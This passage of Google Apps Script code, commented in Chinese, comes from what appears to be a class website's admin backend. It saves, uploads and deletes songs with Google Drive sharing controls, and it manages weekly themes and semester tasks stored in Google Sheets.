        sheet.getRange(r + 1, durCol + 1).setNumberFormat('@').setValue(realDur);
        updatedCount++;
      }
    }
  }

  clearAppDataCache_();
  return { success: true, updatedCount: updatedCount };
}

/**
 * 批次寫入歌曲時長，確保儲存格設為純文字 (@)
 * @param {Object} durationsMap - { [songId]: "02:43", ... }
 */
function batchUpdateSongDurations_(durationsMap) {
  if (!durationsMap || typeof durationsMap !== 'object') {
    return { success: false, error: '無效的時長資料' };
  }
  const sheets = ensureSongSheetsExist_();
  const sheet = sheets.songSheet;
  const data = sheet.getDataRange().getValues();
  if (data.length <= 1) return { success: true, updatedCount: 0 };

  const headers = data[0].map(function(h) { return String(h).trim(); });
  const idCol = headers.indexOf('id');
  const durCol = headers.indexOf('duration');
  if (idCol === -1 || durCol === -1) return { success: false, error: '未找到 id 或 duration 欄位' };

  try {
    sheet.getRange(2, durCol + 1, data.length - 1, 1).setNumberFormat('@');
  } catch (e) {}

  let updatedCount = 0;
  for (let r = 1; r < data.length; r++) {
    const id = String(data[r][idCol] || '').trim();
    if (id && durationsMap[id] !== undefined) {
      const val = String(durationsMap[id]).trim();
      sheet.getRange(r + 1, durCol + 1).setNumberFormat('@').setValue(val);
      updatedCount++;
    }
  }

  clearAppDataCache_();
  return { success: true, updatedCount: updatedCount };
}

/**
 * 讀取歌曲清單與類別（依工作表順序）
 */
function getSongsData_() {
  const sheets = ensureSongSheetsExist_();
  const categories = getSheetDataAsObjects_(sheets.catSheet).map(function(r) { return String(r.categoryName || '').trim(); }).filter(Boolean);
  const songs = getSheetDataAsObjects_(sheets.songSheet).filter(function(s) { return s.id || s.title || s.youtubeUrl; });
  songs.forEach(function(s) {
    if (!s.youtubeId) s.youtubeId = extractYouTubeId_(s.youtubeUrl);
  });
  return { songs: songs, categories: categories };
}

/**
 * 新增 / 更新歌曲紀錄（以 id 為鍵）。未附新檔案時，保留原本的檔案連結。
 */
function saveSong(songData, password, opts) {
  if (!checkPassword(password)) return authFail_();
  try {
    songData = songData || {};
    const title = String(songData.title || '').trim();
    const ytCheck = checkStoredUrl_(songData.youtubeUrl === undefined || songData.youtubeUrl === null ? '' : String(songData.youtubeUrl));
    if (ytCheck.error) return { success: false, error: '「YouTube 連結」' + ytCheck.error };
    const dlCheck = checkStoredUrl_(songData.downloadUrl);
    if (dlCheck.error) return { success: false, error: '「下載連結」' + dlCheck.error };
    songData.downloadUrl = dlCheck.value;
    const youtubeUrl = ytCheck.value;
    if (!title) return { success: false, error: '請輸入歌名！' };
    if (!youtubeUrl) return { success: false, error: '請輸入 YouTube 連結！' };
    const youtubeId = extractYouTubeId_(youtubeUrl);
    if (!youtubeId) return { success: false, error: '無法辨識 YouTube 連結，請確認網址是否正確！' };

    let duration = String(songData.duration || '').trim();
    if (!duration || duration === '1' || duration === '00:01') {
      duration = fetchYouTubeDuration_(youtubeId);
    }

    const sheet = ensureSongSheetsExist_().songSheet;
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const idIndex = headers.indexOf('id');
    const durIndex = headers.indexOf('duration');
    const todayStr = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd');
    const id = songData.id || ('SONG-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss'));

    let targetRow = -1;
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][idIndex]) === String(id)) { targetRow = i + 1; break; }
    }

    // 原本那一列（更新時用來保留檔案資訊、判斷「不開放下載」有沒有改變）
    const prev = {};
    if (targetRow > -1) headers.forEach(function(h, ci) { prev[h] = data[targetRow - 1][ci]; });
    const prevBlocked = songNoDownload_(prev.noDownload);
    const prevFileId = String(prev.driveFileId || '').trim();
    // 沒帶 noDownload（例如舊版畫面）→ 沿用原本的設定，不會意外變回開放
    const blocked = songData.noDownload === undefined ? prevBlocked : songNoDownload_(songData.noDownload);

    const fieldMap = {
      id: id,
      category: String(songData.category || '').trim(),
      title: title,
      youtubeUrl: youtubeUrl,
      youtubeId: youtubeId,
      duration: duration,
      fileName: songData.fileName || '',
      fileSize: songData.fileSize || '',
      driveFileId: songData.driveFileId || '',
      downloadUrl: songData.downloadUrl || '',
      updatedAt: songData.updatedAt || todayStr,
      noDownload: blocked ? true : ''
    };
    // 安全網：更新時若沒帶檔案資訊（例如畫面拿的是公開資料，不開放下載的歌曲沒有這些欄位），保留原本的，絕不清空
    if (targetRow > -1 && !fieldMap.driveFileId && prevFileId) {
      SONG_FILE_FIELDS.forEach(function(k) { fieldMap[k] = prev[k] === undefined ? '' : prev[k]; });
    }
    const fileId = String(fieldMap.driveFileId || '').trim();

    // Drive 存取：改成不開放 → 檔案設私人並搬到私人資料夾；改回開放 → 搬回公開資料夾；換了檔案且不開放 → 舊檔也一併設私人
    let accessWarning = '';
    const accessDone = !!(opts && opts.accessApplied);
    if (blocked) {
      if (fileId && !accessDone) {
        const a = applySongFileAccess_(fileId, true);
        if (!a.ok) accessWarning = a.error;
      }
      if (targetRow > -1 && prevFileId && prevFileId !== fileId) {
        const a2 = applySongFileAccess_(prevFileId, true);
        if (!a2.ok && !accessWarning) accessWarning = a2.error;
      }
    } else if (targetRow > -1 && prevBlocked && fileId) {
      const a = applySongFileAccess_(fileId, false);
      if (!a.ok) accessWarning = a.error;
    }
    const warnObj = accessWarning ? { warning: '已設為不開放（前台資料已不含下載網址），但 Google Drive 權限調整失敗：' + accessWarning + '。請到 Drive 手動把該音樂檔設為私人。' } : {};

    if (targetRow > -1) {
      headers.forEach(function(h, colIdx) {
        if (fieldMap[h] !== undefined) {
          const cell = sheet.getRange(targetRow, colIdx + 1);
          if (h === 'duration') {
            cell.setNumberFormat('@').setValue(String(fieldMap[h] || ''));
          } else {
            cell.setValue(fieldMap[h]);
          }
        }
      });
      clearAppDataCache_();
      return Object.assign({ success: true, message: '歌曲資訊已成功更新！', songId: id, noDownload: blocked }, warnObj);
    }
    sheet.appendRow(headers.map(function(h) { return fieldMap[h] !== undefined ? fieldMap[h] : ''; }));
    if (durIndex > -1) {
      sheet.getRange(sheet.getLastRow(), durIndex + 1).setNumberFormat('@').setValue(String(fieldMap.duration || ''));
    }
    clearAppDataCache_();
    return Object.assign({ success: true, message: '新歌曲已成功加入清單！', songId: id, noDownload: blocked }, warnObj);
  } catch (err) {
    return { success: false, error: '儲存歌曲失敗: ' + err.toString() };
  }
}

/**
 * 上傳音樂檔至 Songs 資料夾，並登記 / 更新歌曲紀錄
 */
function uploadSong(songMeta, fileObj, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (!fileObj || !fileObj.base64) return { success: false, error: '沒有收到音樂檔內容！' };
    songMeta = songMeta || {};
    const ytMetaCheck = checkStoredUrl_(songMeta.youtubeUrl === undefined || songMeta.youtubeUrl === null ? '' : String(songMeta.youtubeUrl));
    if (ytMetaCheck.error) return { success: false, error: '「YouTube 連結」' + ytMetaCheck.error };
    const blocked = songNoDownload_(songMeta.noDownload);
    // 不開放下載：直接建立在私人資料夾，不會有「先公開再改私人」的空窗
    const rootFolder = blocked ? getSongPrivateFolder_() : DriveApp.getFolderById(SONGS_FOLDER_ID);
    const decodedBytes = Utilities.base64Decode(fileObj.base64);
    const blob = Utilities.newBlob(decodedBytes, fileObj.mimeType || 'audio/mpeg', fileObj.name);
    const newFile = rootFolder.createFile(blob);
    try {
      if (blocked) newFile.setSharing(DriveApp.Access.PRIVATE, DriveApp.Permission.NONE);
      else newFile.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
    } catch (e) {
      if (blocked) {
        try { newFile.setTrashed(true); } catch (e2) {}
        return { success: false, error: '無法把音樂檔設為私人，已取消上傳：' + e };
      }
    }

    const fileId = newFile.getId();
    const songData = {
      id: songMeta.id,
      category: songMeta.category,
      title: songMeta.title,
      youtubeUrl: songMeta.youtubeUrl,
      duration: songMeta.duration,
      fileName: fileObj.name,
      fileSize: decodedBytes.length,
      driveFileId: fileId,
      downloadUrl: 'https://drive.google.com/uc?export=download&id=' + fileId,
      noDownload: blocked
    };
    const saveResult = saveSong(songData, password, { accessApplied: true });
    if (!saveResult.success) {
      // 紀錄寫入失敗時，移除剛上傳的檔案，避免遺留無人引用的檔案
      try { newFile.setTrashed(true); } catch (e) {}
      return saveResult;
    }
    return {
      success: true,
      message: '歌曲與音樂檔已成功上傳並發佈！',
      songId: saveResult.songId,
      fileId: fileId,
      fileName: songData.fileName,
      fileSize: songData.fileSize,
      downloadUrl: songData.downloadUrl,
      noDownload: blocked,
      warning: saveResult.warning
    };
  } catch (err) {
    return { success: false, error: '上傳音樂檔失敗: ' + err.toString() };
  }
}

/**
 * 刪除歌曲紀錄（僅移除清單項目，不刪除 Google Drive 內的音樂檔）
 */
function deleteSong(songId, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const sheet = ensureSongSheetsExist_().songSheet;
    const data = sheet.getDataRange().getValues();
    const idIndex = data[0].map(function(h) { return String(h).trim(); }).indexOf('id');
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][idIndex]) === String(songId)) {
        sheet.deleteRow(i + 1);
        clearAppDataCache_();
        return { success: true, message: '歌曲已自清單移除！' };
      }
    }
    return { success: false, error: '找不到該歌曲編號' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

// -------------------------------------------------------------
// 主題活動 (Themes)
// -------------------------------------------------------------

const THEME_HEADERS = ['id', 'semester', 'week', 'startDate', 'endDate', 'themeName', 'themeConcept', 'goals', 'photos', 'updatedAt'];
const THEME_DEFAULT_SEMESTERS = ['115 上學期', '115 下學期'];

/**
 * 確保 ThemeSemesters（學期）與 Themes（每週主題）兩個工作表與欄位存在；缺少的欄位會自動補上
 */
function ensureThemeSheetsExist_() {
  const ss = getSpreadsheet_();
  if (!ss) throw new Error('無法開啟 Google 試算表');

  let semSheet = ss.getSheetByName('ThemeSemesters');
  if (!semSheet) {
    semSheet = ss.insertSheet('ThemeSemesters');
    semSheet.appendRow(['semesterName']);
    semSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#FEF3C7');
    semSheet.getRange(2, 1, THEME_DEFAULT_SEMESTERS.length, 1).setValues(THEME_DEFAULT_SEMESTERS.map(function(c) { return [c]; }));
  }

  // ThemeSemesters 的第二欄 overviewImage：該學期的「主題架構圖」（Drive 圖檔連結或檔案 ID）；缺少時自動補上標題，老師在對應學期那一列貼上連結即可
  const semLastCol = Math.max(semSheet.getLastColumn(), 1);
  const semHeaders = semSheet.getRange(1, 1, 1, semLastCol).getValues()[0].map(function(h) { return String(h).trim(); });
  if (semHeaders.indexOf('overviewImage') === -1) {
    semSheet.getRange(1, semHeaders.length + 1).setValue('overviewImage').setFontWeight('bold').setBackground('#FEF3C7');
    semHeaders.push('overviewImage');
  }

  // tasksOverviewImage：該學期「學期任務」頁的選填總覽圖（Drive 圖檔連結或檔案 ID；後台「學期任務管理」可設定，也可直接在試算表貼）
  if (semHeaders.indexOf(TASK_OVERVIEW_HEADER) === -1) {
    semSheet.getRange(1, semHeaders.length + 1).setValue(TASK_OVERVIEW_HEADER).setFontWeight('bold').setBackground('#FEF3C7');
    semHeaders.push(TASK_OVERVIEW_HEADER);
  }

  let themeSheet = ss.getSheetByName('Themes');
  if (!themeSheet) {
    themeSheet = ss.insertSheet('Themes');
    themeSheet.appendRow(THEME_HEADERS);
    themeSheet.getRange(1, 1, 1, THEME_HEADERS.length).setFontWeight('bold').setBackground('#FEF3C7');
    themeSheet.setFrozenRows(1);
  } else {
    const lastCol = Math.max(themeSheet.getLastColumn(), 1);
    const headers = themeSheet.getRange(1, 1, 1, lastCol).getValues()[0].map(function(h) { return String(h).trim(); });
    THEME_HEADERS.forEach(function(h) {
      if (headers.indexOf(h) === -1) {
        themeSheet.getRange(1, headers.length + 1).setValue(h).setFontWeight('bold').setBackground('#FEF3C7');
        headers.push(h);
      }
    });
  }
  return { themeSheet: themeSheet, semSheet: semSheet };
}

/**
 * 將儲存格中的 JSON 文字安全轉為陣列
 */
function parseThemeJsonArray_(raw) {
  if (Array.isArray(raw)) return raw;
  const str = String(raw || '').trim();
  if (!str) return [];
  try {
    const parsed = JSON.parse(str);
    return Array.isArray(parsed) ? parsed : [];
  } catch (e) {
    return [];
  }
}

/**
 * 從儲存格取出 Drive 檔案 ID：可貼完整連結（.../file/d/<id>/view、open?id=<id>、uc?id=<id>）或直接貼檔案 ID；格式不合回傳空字串。
 * 回傳的 ID 只含 Drive ID 字元（前端用它組出縮圖網址，所以必須先過濾）。
 */
function driveFileIdFromCell_(v) {
  const str = String(v == null ? '' : v).trim();
  if (!str) return '';
  let m = /\/d\/([A-Za-z0-9_-]{10,100})(?:[/?#]|$)/.exec(str) || /[?&]id=([A-Za-z0-9_-]{10,100})(?:[&#]|$)/.exec(str);
  if (m) return m[1];
  return /^[A-Za-z0-9_-]{20,100}$/.test(str) ? str : '';
}

/**
 * ThemeSemesters 列 → { 學期名稱: 圖檔 ID }；沒有設定或格式不合的學期不列入。
 */
function parseThemeOverviews_(rows) {
  const out = {};
  (rows || []).forEach(function(r) {
    const name = String((r && r.semesterName) || '').trim();
    const id = driveFileIdFromCell_(r && r.overviewImage);
    if (name && id) out[name] = id;
  });
  return out;
}

/**
 * 讀取每週主題與學期清單
 */
/**
 * 主題單列整理。公開資料不放重複欄位：name／concept／results 與 themeName／themeConcept／photos 內容相同，
 * 前台本來就是「新欄位優先、舊欄位備援」（theme.themeName || theme.name），所以不再輸出舊欄位。
 */
function normalizeThemeRow_(t) {
  t.id = String(t.id || '');
  t.semester = String(t.semester || '').trim();
  t.week = String(t.week || '').trim();
  t.startDate = String(t.startDate || '').trim();
  t.endDate = String(t.endDate || '').trim();
  t.themeName = String(t.themeName || '').trim();
  t.themeConcept = String(t.themeConcept || '').trim();
  t.dateRange = (t.startDate ? (t.startDate + (t.endDate ? (' ~ ' + t.endDate) : '')) : '');
  t.goals = parseThemeJsonArray_(t.goals).map(function(g) {
    return { activity: String((g && g.activity) || ''), course: String((g && g.course) || '') };
  });
  t.photos = parseThemeJsonArray_(t.photos).map(function(p) { return String(p || '').trim(); }).filter(Boolean);
  return t;
}

function getThemesData_() {
  const sheets = ensureThemeSheetsExist_();
  const semRows = getSheetDataAsObjects_(sheets.semSheet);
  const semesters = semRows.map(function(r) { return String(r.semesterName || '').trim(); }).filter(Boolean);
  const overviews = parseThemeOverviews_(semRows);
  const themes = getSheetDataAsObjects_(sheets.themeSheet).filter(function(t) { return t.id || t.themeName || t.week; });
  themes.forEach(normalizeThemeRow_);
  themes.sort(function(a, b) {
    if (b.startDate && a.startDate && b.startDate !== a.startDate) {
      return String(b.startDate).localeCompare(String(a.startDate));
    }
    var weekNumA = parseInt((String(a.week || '').match(/\d+/) || [0])[0], 10);
    var weekNumB = parseInt((String(b.week || '').match(/\d+/) || [0])[0], 10);
    if (weekNumB !== weekNumA && weekNumA > 0 && weekNumB > 0) {
      return weekNumB - weekNumA;
    }
    return String(b.id || '').localeCompare(String(a.id || ''));
  });
  return { themes: themes, semesters: semesters, overviews: overviews };
}

/**
 * 新增 / 更新每週主題（以 id 為鍵）
 */
function saveTheme(themeData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    themeData = themeData || {};
    const themeName = String(themeData.themeName || '').trim();
    const week = String(themeData.week || '').trim();
    if (!week) return { success: false, error: '請輸入週別！' };
    if (!themeName) return { success: false, error: '請輸入主題名稱！' };

    const goals = (Array.isArray(themeData.goals) ? themeData.goals : []).map(function(g) {
      return { activity: String((g && g.activity) || '').trim(), course: String((g && g.course) || '').trim() };
    }).filter(function(g) { return g.activity || g.course; });
    const photos = (Array.isArray(themeData.photos) ? themeData.photos : []).map(function(p) { return String(p || '').trim(); }).filter(Boolean);

    const sheet = ensureThemeSheetsExist_().themeSheet;
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const idIndex = headers.indexOf('id');
    const todayStr = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd');
    const id = themeData.id || ('THEME-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss'));

    let targetRow = -1;
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][idIndex]) === String(id)) { targetRow = i + 1; break; }
    }

    const fieldMap = {
      id: id,
      semester: String(themeData.semester || '').trim(),
      week: week,
      startDate: String(themeData.startDate || '').trim(),
      endDate: String(themeData.endDate || '').trim(),
      themeName: themeName,
      themeConcept: String(themeData.themeConcept || ''),
      goals: JSON.stringify(goals),
      photos: JSON.stringify(photos),
      updatedAt: todayStr
    };
    const textCols = ['week', 'startDate', 'endDate'];

    if (targetRow === -1) {
      targetRow = sheet.getLastRow() + 1;
      
    }
    headers.forEach(function(h, colIdx) {
      if (fieldMap[h] === undefined) return;
      const cell = sheet.getRange(targetRow, colIdx + 1);
      if (textCols.indexOf(h) > -1) cell.setNumberFormat('@');
      cell.setValue(fieldMap[h]);
    });
    clearAppDataCache_();
    return { success: true, message: '每週主題已儲存！', themeId: id };
  } catch (err) {
    return { success: false, error: '儲存主題失敗: ' + err.toString() };
  }
}

/**
 * 刪除每週主題
 */
function deleteTheme(themeId, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const sheet = ensureThemeSheetsExist_().themeSheet;
    const data = sheet.getDataRange().getValues();
    const idIndex = data[0].map(function(h) { return String(h).trim(); }).indexOf('id');
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][idIndex]) === String(themeId)) {
        sheet.deleteRow(i + 1);
        clearAppDataCache_();
        return { success: true, message: '主題已刪除！' };
      }
    }
    return { success: false, error: '找不到該主題編號' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

// -------------------------------------------------------------
// 學期任務（班級小任務、家長配合事項）：每學期開始時更新一次的條列式內容，前台以「圖示卡片」呈現。
// SemesterTasks 工作表：id、semester（學期，沿用 ThemeSemesters 的名稱）、group（類別，只能是下列兩種）、
// order（同學期同類別內的順序）、icon（一個表情符號）、title（標題）、description（選填的一行說明）、updatedAt。
// 各學期的選填總覽圖放在 ThemeSemesters 的 tasksOverviewImage 欄。
// -------------------------------------------------------------
const SEM_TASK_SHEET = 'SemesterTasks';
const SEM_TASK_HEADERS = ['id', 'semester', 'group', 'order', 'icon', 'title', 'description', 'updatedAt'];
const SEM_TASK_GROUPS = ['班級小任務', '家長配合事項'];
const SEM_TASK_SEMESTER_MAX = 60;
const SEM_TASK_TITLE_MAX = 100;
const SEM_TASK_DESC_MAX = 500;
const SEM_TASK_ICON_MAX = 16;      // 一個表情符號可能由多個字元組成（膚色、組合字），留寬一點
const SEM_TASK_ORDER_MAX = 999;
const SEM_TASK_MAX_ROWS = 300;
const TASK_OVERVIEW_HEADER = 'tasksOverviewImage';

function ensureSemesterTasksSheet_() {
  const ss = getSpreadsheet_();
  if (!ss) throw new Error('無法開啟 Google 試算表');
  let sheet = ss.getSheetByName(SEM_TASK_SHEET);
  if (!sheet) {
    sheet = ss.insertSheet(SEM_TASK_SHEET);
    sheet.appendRow(SEM_TASK_HEADERS);
    sheet.getRange(1, 1, 1, SEM_TASK_HEADERS.length).setFontWeight('bold').setBackground('#FEF3C7');
    sheet.setFrozenRows(1);
  } else {
    const lastCol = Math.max(sheet.getLastColumn(), 1);
    const headers = sheet.getRange(1, 1, 1, lastCol).getValues()[0].map(function(h) { return String(h).trim(); });
    SEM_TASK_HEADERS.forEach(function(h) {
      if (headers.indexOf(h) === -1) {
        sheet.getRange(1, headers.length + 1).setValue(h).setFontWeight('bold').setBackground('#FEF3C7');
        headers.push(h);
      }
    });
  }
  return sheet;
}

/** 順序：1～999 的整數；其他一律視為沒有（排最後）。 */
function semTaskOrderOf_(v) {
  const n = Math.floor(Number(v));
  return (isFinite(n) && n >= 1 && n <= SEM_TASK_ORDER_MAX) ? n : SEM_TASK_ORDER_MAX + 1;
}

/** 試算表列 → 前台用的任務清單：略過沒有學期、沒有標題、類別不合法的列；依類別（班級小任務在前）、順序、原列順序排列。 */
function parseSemesterTasks_(rows) {
  const list = [];
  (rows || []).forEach(function(r, i) {
    if (!r) return;
    const group = String(r.group || '').trim();
    const semester = String(r.semester || '').trim();
    const title = String(r.title === undefined || r.title === null ? '' : r.title).trim();
    if (SEM_TASK_GROUPS.indexOf(group) === -1 || !semester || !title) return;
    list.push({
      id: String(r.id || ''),
      semester: semester,
      group: group,
      order: semTaskOrderOf_(r.order),
      icon: String(r.icon === undefined || r.icon === null ? '' : r.icon).trim().slice(0, SEM_TASK_ICON_MAX),
      title: title.slice(0, SEM_TASK_TITLE_MAX),
      description: String(r.description === undefined || r.description === null ? '' : r.description).trim().slice(0, SEM_TASK_DESC_MAX),
      updatedAt: String(r.updatedAt || '').trim(),
      _i: i
    });
  });
  list.sort(function(a, b) {
    const g = SEM_TASK_GROUPS.indexOf(a.group) - SEM_TASK_GROUPS.indexOf(b.group);
    return g || (a.order - b.order) || (a._i - b._i);
  });
  list.forEach(function(t) { delete t._i; });
  return list;
}

/** ThemeSemesters 列 → { 學期: 總覽圖檔 ID }（沒有設定或格式不合的學期不列入）。 */
function parseTaskOverviews_(rows) {
  const out = {};
  (rows || []).forEach(function(r) {
    const name = String((r && r.semesterName) || '').trim();
    const id = driveFileIdFromCell_(r && r[TASK_OVERVIEW_HEADER]);
    if (name && id) out[name] = id;
  });
  return out;
}

function getSemesterTasksData_() {
  const sheet = ensureSemesterTasksSheet_();
  const semSheet = ensureThemeSheetsExist_().semSheet;
  return {
    tasks: parseSemesterTasks_(getSheetDataAsObjects_(sheet)),
    overviews: parseTaskOverviews_(getSheetDataAsObjects_(semSheet))
  };
}

/** 檢查並整理要儲存的欄位。回傳 { error } 或 { value }。 */
function validateSemesterTask_(d) {
  d = d || {};
  const semester = String(d.semester || '').trim();
  const group = String(d.group || '').trim();
  const title = String(d.title === undefined || d.title === null ? '' : d.title).trim();
  const description = String(d.description === undefined || d.description === null ? '' : d.description).trim();
  const icon = String(d.icon === undefined || d.icon === null ? '' : d.icon).trim();
  if (!semester) return { error: '請選擇學期！' };
  if (semester.length > SEM_TASK_SEMESTER_MAX) return { error: '學期名稱太長。' };
  if (SEM_TASK_GROUPS.indexOf(group) === -1) return { error: '請選擇類別（' + SEM_TASK_GROUPS.join('或') + '）！' };
  if (!title) return { error: '請輸入標題！' };
  if (title.length > SEM_TASK_TITLE_MAX) return { error: '標題最多 ' + SEM_TASK_TITLE_MAX + ' 字。' };
  if (description.length > SEM_TASK_DESC_MAX) return { error: '說明最多 ' + SEM_TASK_DESC_MAX + ' 字。' };
  if (icon.length > SEM_TASK_ICON_MAX) return { error: '圖示請只放一個表情符號。' };
  let order = null;
  if (d.order !== undefined && d.order !== null && String(d.order).trim() !== '') {
    order = Math.floor(Number(d.order));
    if (!isFinite(order) || order < 1 || order > SEM_TASK_ORDER_MAX) return { error: '順序請填 1～' + SEM_TASK_ORDER_MAX + ' 的整數。' };
  }
  return { value: { semester: semester, group: group, title: title, description: description, icon: icon, order: order } };
}

function semTaskNewId_() {
  return 'TASK-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss') + '-' + Utilities.getUuid().replace(/-/g, '').slice(0, 4);
}

/** 把一筆資料寫進指定列（targetRow）。文字欄一律設為純文字格式，避免「=」開頭的內容被當成公式。 */
function semTaskWriteRow_(sheet, headers, targetRow, fieldMap) {
  const textCols = ['id', 'semester', 'group', 'icon', 'title', 'description', 'updatedAt'];
  headers.forEach(function(h, colIdx) {
    if (fieldMap[h] === undefined) return;
    const cell = sheet.getRange(targetRow, colIdx + 1);
    if (textCols.indexOf(h) > -1) cell.setNumberFormat('@');
    cell.setValue(fieldMap[h]);
  });
}

/** 新增 / 更新一筆學期任務（以 id 為鍵）。 */
function saveSemesterTask(taskData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const v = validateSemesterTask_(taskData);
    if (v.error) return { success: false, error: v.error };
    const t = v.value;
    const sheet = ensureSemesterTasksSheet_();
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const idIndex = headers.indexOf('id'), semIndex = headers.indexOf('semester'), grpIndex = headers.indexOf('group'), ordIndex = headers.indexOf('order');
    const wantedId = String((taskData && taskData.id) || '').trim();
    let targetRow = -1;
    if (wantedId) {
      for (let i = 1; i < data.length; i++) {
        if (String(data[i][idIndex]) === wantedId) { targetRow = i + 1; break; }
      }
    }
    if (targetRow === -1 && data.length - 1 >= SEM_TASK_MAX_ROWS) return { success: false, error: '學期任務已達上限（' + SEM_TASK_MAX_ROWS + ' 筆），請先刪除不用的舊資料。' };
    // 沒填順序：編輯既有的（學期與類別沒變）維持原順序；其餘接在同學期同類別的最後面
    let order = t.order;
    if (order === null && targetRow !== -1 && String(data[targetRow - 1][semIndex]).trim() === t.semester && String(data[targetRow - 1][grpIndex]).trim() === t.group) {
      const keep = semTaskOrderOf_(data[targetRow - 1][ordIndex]);
      if (keep <= SEM_TASK_ORDER_MAX) order = keep;
    }
    if (order === null) {
      let max = 0;
      for (let i = 1; i < data.length; i++) {
        if (String(data[i][semIndex]).trim() === t.semester && String(data[i][grpIndex]).trim() === t.group && i + 1 !== targetRow) {
          const o = semTaskOrderOf_(data[i][ordIndex]);
          if (o <= SEM_TASK_ORDER_MAX && o > max) max = o;
        }
      }
      order = Math.min(max + 1, SEM_TASK_ORDER_MAX);
    }
    const id = targetRow === -1 ? semTaskNewId_() : wantedId;
    if (targetRow === -1) targetRow = sheet.getLastRow() + 1;
    semTaskWriteRow_(sheet, headers, targetRow, {
      id: id, semester: t.semester, group: t.group, order: order, icon: t.icon, title: t.title, description: t.description,
      updatedAt: Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd')
    });
    clearAppDataCache_();
    return { success: true, message: '學期任務已儲存！', taskId: id, order: order };
  } catch (err) {
    return { success: false, error: '儲存學期任務失敗: ' + err.toString() };
  }
}

/** 刪除一筆學期任務。 */
function deleteSemesterTask(taskId, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const id = String(taskId === undefined || taskId === null ? '' : taskId).trim();
    if (!id) return { success: false, error: '缺少任務編號' };
    const sheet = ensureSemesterTasksSheet_();
    const data = sheet.getDataRange().getValues();
    const idIndex = data[0].map(function(h) { return String(h).trim(); }).indexOf('id');
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][idIndex]) === id) {
        sheet.deleteRow(i + 1);
        clearAppDataCache_();
        return { success: true, message: '學期任務已刪除！' };
      }
    }
    return { success: false, error: '找不到該任務編號' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/** 把某學期的任務整批複製到另一個學期（新學期開始時用；目標學期必須還沒有任何任務，避免重複）。 */
function copySemesterTasks(fromSemester, toSemester, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const from = String(fromSemester === undefined || fromSemester === null ? '' : fromSemester).trim();
    const to = String(toSemester === undefined || toSemester === null ? '' : toSemester).trim();
    if (!from || !to) return { success: false, error: '請選擇要複製的學期與目標學期！' };
    if (to.length > SEM_TASK_SEMESTER_MAX) return { success: false, error: '學期名稱太長。' };
    if (from === to) return { success: false, error: '來源與目標學期不能相同！' };
    const sheet = ensureSemesterTasksSheet_();
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const semIndex = headers.indexOf('semester');
    const rows = getSheetDataAsObjects_(sheet);
    const sources = parseSemesterTasks_(rows.filter(function(r) { return String(r.semester || '').trim() === from; }));
    if (sources.length === 0) return { success: false, error: '「' + from + '」沒有任何學期任務可以複製。' };
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][semIndex]).trim() === to) return { success: false, error: '「' + to + '」已經有學期任務，為避免重複不會覆蓋；請先刪除，或逐筆新增。' };
    }
    if (data.length - 1 + sources.length > SEM_TASK_MAX_ROWS) return { success: false, error: '學期任務已達上限（' + SEM_TASK_MAX_ROWS + ' 筆），請先刪除不用的舊資料。' };
    const today = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd');
    const stamp = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss');
    let row = sheet.getLastRow() + 1;
    sources.forEach(function(t, i) {
      semTaskWriteRow_(sheet, headers, row++, {
        id: 'TASK-' + stamp + '-' + ('0' + (i + 1)).slice(-2) + Utilities.getUuid().replace(/-/g, '').slice(0, 3),
        semester: to, group: t.group, order: t.order, icon: t.icon, title: t.title, description: t.description, updatedAt: today
      });
    });
    clearAppDataCache_();
    return { success: true, message: '已把「' + from + '」的 ' + sources.length + ' 筆學期任務複製到「' + to + '」！', count: sources.length };
  } catch (err) {
    return { success: false, error: '複製學期任務失敗: ' + err.toString() };
  }
}

/** 設定（或清除）某學期「學期任務」頁的選填總覽圖。link 空白＝清除；只接受 Drive 連結或檔案 ID，存進試算表的是純檔案 ID。 */
function saveTaskOverview(semester, link, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const sem = String(semester === undefined || semester === null ? '' : semester).trim();
    if (!sem) return { success: false, error: '請選擇學期！' };
    const raw = String(link === undefined || link === null ? '' : link).trim();
    let fileId = '';
    if (raw) {
      fileId = driveFileIdFromCell_(raw);
      if (!fileId) return { success: false, error: '連結格式不對：請貼 Google Drive 圖檔的共用連結或檔案 ID。' };
    }
    const semSheet = ensureThemeSheetsExist_().semSheet;
    const data = semSheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const nameIdx = headers.indexOf('semesterName'), colIdx = headers.indexOf(TASK_OVERVIEW_HEADER);
    if (nameIdx === -1 || colIdx === -1) return { success: false, error: 'ThemeSemesters 工作表欄位不完整' };
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][nameIdx]).trim() === sem) {
